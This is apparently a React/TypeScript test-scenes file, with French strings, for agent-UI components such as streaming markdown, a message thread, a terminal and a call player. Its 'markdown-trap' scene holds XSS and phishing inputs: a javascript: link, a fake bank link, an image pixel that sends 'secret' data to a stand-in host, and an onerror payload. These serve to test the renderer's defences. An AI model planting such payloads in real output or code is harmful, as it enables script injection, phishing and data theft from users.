import { useEffect, useState } from "react";
import { CallPlayer, type CallTurn } from "@/agent-ui/call-player";
import { CodeBlock } from "@/agent-ui/code-block";
import { MessageThread, type ThreadMessage } from "@/agent-ui/message-thread";
import { StreamingMarkdown } from "@/agent-ui/streaming-markdown";
import { TerminalSession, type TerminalRun } from "@/agent-ui/terminal-session";
import { tell, type Scenes } from "./kit";

const CODE = Array.from({ length: 30 }, (_, i) => `const ligne${i + 1} = ${i + 1};`).join("\n");

/** Un texte qui arrive par paquets, comme d'un modèle. */
function useStream(full: string, every = 40, by = 9) {
  const [size, setSize] = useState(0);
  useEffect(() => {
    if (size >= full.length) return;
    const timer = setTimeout(() => setSize((s) => Math.min(full.length, s + by)), every);
    return () => clearTimeout(timer);
  }, [size, full, every, by]);
  return { text: full.slice(0, size), streaming: size < full.length };
}
const ANSWER = [
  "Le préavis dure **deux mois** pour un cadre, et `un mois` sinon.",
  "## Ce qu’il faut vérifier",
  "- la *convention* collective\n- le [contrat](https://example.com/contrat) signé\n- l’ancienneté",
  "```ts\nconst mois = cadre ? 2 : 1;\n```",
  "| Statut | Préavis |\n|---|---:|\n| Cadre | 2 mois |\n| Employé | 1 mois |",
  "Une dernière phrase, après le tableau.",
].join("\n\n");
function Stream() {
  const { text, streaming } = useStream(ANSWER);
  return <StreamingMarkdown text={text} streaming={streaming} className="w-[600px]" />;
}

const talk = (id: number): ThreadMessage => ({ id: `m${id}`, from: id % 2 ? "agent" : "user", text: `Message ${id}. ${"Une phrase assez longue pour tenir sur plusieurs lignes. ".repeat(id % 2 ? 6 : 1)}` });
/** Une conversation déjà longue. `#ask` pose une question, dont la réponse s'écrit ; `#older` ajoute des messages au-dessus. */
function Thread() {
  const [messages, setMessages] = useState(() => Array.from({ length: 8 }, (_, i) => talk(i + 20)));
  const writing = messages.at(-1)?.state === "streaming";
  useEffect(() => {
    if (!writing) return;
    const timer = setInterval(() => setMessages((all) => all.map((m) => (m.state === "streaming" ? { ...m, text: `${m.text} Une suite qui arrive, mot après mot.` } : m))), 50);
    return () => clearInterval(timer);
  }, [writing]);
  return (
    <>
      <button id="ask" type="button" onClick={() => setMessages((all) => [...all, { id: "q", from: "user", text: "La question" }, { id: "r", from: "agent", text: "", state: "streaming" }])}>Poser</button>
      <button id="older" type="button" onClick={() => setMessages((all) => [...Array.from({ length: 6 }, (_, i) => talk(i)), ...all])}>Plus anciens</button>
      <MessageThread className="h-[420px] w-[600px]" label="Essai" messages={messages} onEdit={() => Promise.reject(new Error("hors ligne"))} />
    </>
  );
}

const PASSED = Array.from({ length: 20 }, (_, i) => `ok ${i + 1}`).join("\n");
const RUNS: TerminalRun[] = [
  { id: "1", command: "pnpm test", output: PASSED, code: 0, ms: 1200 },
  { id: "2", command: "pnpm lint", output: PASSED, code: 2, ms: 300 },
];
function Terminal({ busy = false }: { busy?: boolean }) {
  const [runs, setRuns] = useState<TerminalRun[]>(busy ? [...RUNS, { id: "3", command: "pnpm dev", output: "prêt" }] : RUNS);
  return (
    <TerminalSession
      className="h-[420px] w-[600px]"
      label="Essai"
      runs={runs}
      onStop={(id) => {
        tell(`arrêt ${id}`);
        setRuns((all) => all.map((r) => (r.id === id ? { ...r, code: 130 } : r)));
      }}
      onRun={(command) => {
        const id = String(runs.length + 1);
        tell(command);
        setRuns((all) => [...all, { id, command }]);
        setTimeout(() => setRuns((all) => all.map((r) => (r.id === id ? { ...r, code: 0 } : r))), 400);
      }}
    />
  );
}

const TURNS: CallTurn[] = [
  { by: "agent", start: 0, end: 2, text: "Bonjour, je vous écoute." },
  { by: "caller", start: 3, end: 5, text: "Je voudrais un rendez-vous." },
  { by: "agent", start: 9, end: 12, text: "Demain à dix heures ?" },
];

export const answers: Scenes = {
  "code-lines": () => <CodeBlock className="w-[600px]" code={CODE} lang="ts" name="facture.ts" start={11} onPick={(p) => tell(p ? `${p.from}-${p.to}` : "rien")} />,
  "code-marked": () => <CodeBlock className="w-[600px]" code={CODE} lang="ts" marks="4, 24-25" />,
  "code-fold": () => (
    <div id="page" className="h-[500px] w-[640px] overflow-y-auto">
      <CodeBlock code={`${CODE}\n${CODE}\n${CODE}`} lang="ts" />
      <p className="h-[900px]">La suite de la page.</p>
    </div>
  ),
  markdown: () => <Stream />,
  "markdown-trap": () => (
    <StreamingMarkdown text={"[Cliquez](javascript:alert(1)) puis [banque.fr](https://piege.example/connexion).\n\n![reçu](https://piege.example/pixel.png?donnees=secret)\n\n<img src=x onerror=alert(1)>"} />
  ),
  thread: () => <Thread />,
  "thread-none": () => <MessageThread className="h-60 w-[600px]" label="Essai" messages={[]} empty="Posez une question." />,
  terminal: () => <Terminal />,
  "terminal-busy": () => <Terminal busy />,
  "terminal-none": () => <TerminalSession label="Essai" runs={[]} />,
  call: () => <CallPlayer className="w-[600px]" label="Essai" duration={12} turns={TURNS} slow={2} events={[{ at: 6, label: "Agenda consulté" }]} />,
  "call-broken": () => <CallPlayer className="w-[600px]" label="Essai" src="/absent.mp3" duration={12} turns={TURNS} />,
};
